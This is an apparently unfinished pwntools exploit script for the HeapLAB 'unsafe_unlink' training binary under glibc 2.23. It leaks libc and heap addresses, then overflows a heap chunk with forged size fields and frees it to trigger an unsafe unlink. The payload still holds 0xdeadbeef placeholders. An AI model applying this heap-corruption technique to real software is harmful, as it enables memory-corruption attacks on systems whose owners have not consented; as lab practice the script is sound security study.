#!/usr/bin/python3
from pwn import *

elf = context.binary = ELF("unsafe_unlink")
libc = ELF(elf.runpath + b"/libc.so.6") 

gs = '''
set solib-search-path /home/huhu/CTF-writeups/pwn/heaplab/HeapLAB/.glibc/glibc_2.23_unsafe-unlink/
continue

'''
def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gs)
    else:
        return process(elf.path)

index = 0


def malloc(size):
    global index
    io.send(b"1")
    io.sendafter(b"size: ", f"{size}".encode())
    io.recvuntil(b"> ")
    index += 1
    return index - 1

def edit(index, data):
    io.send(b"2")
    io.sendafter(b"index: ", f"{index}".encode())
    io.sendafter(b"data: ", data)
    io.recvuntil(b"> ")

def free(index):
    io.send(b"3")
    io.sendafter(b"index: ", f"{index}".encode())
    io.recvuntil(b"> ")

io = start()

io.recvuntil(b"puts() @ ")
libc.address = int(io.recvline(), 16) - libc.sym.puts

io.recvuntil(b"heap @ ")
heap = int(io.recvline(), 16)
io.recvuntil(b"> ")
io.timeout = 0.1


hehe = malloc(0x88)
huhu = malloc(0x88)
edit(hehe, p64(0xdeadbeef) + p64(0xdeadbeef) + (96+16) * p8(0x0) + p64(0x90) + p64(0x90))
free(1)

io.interactive()
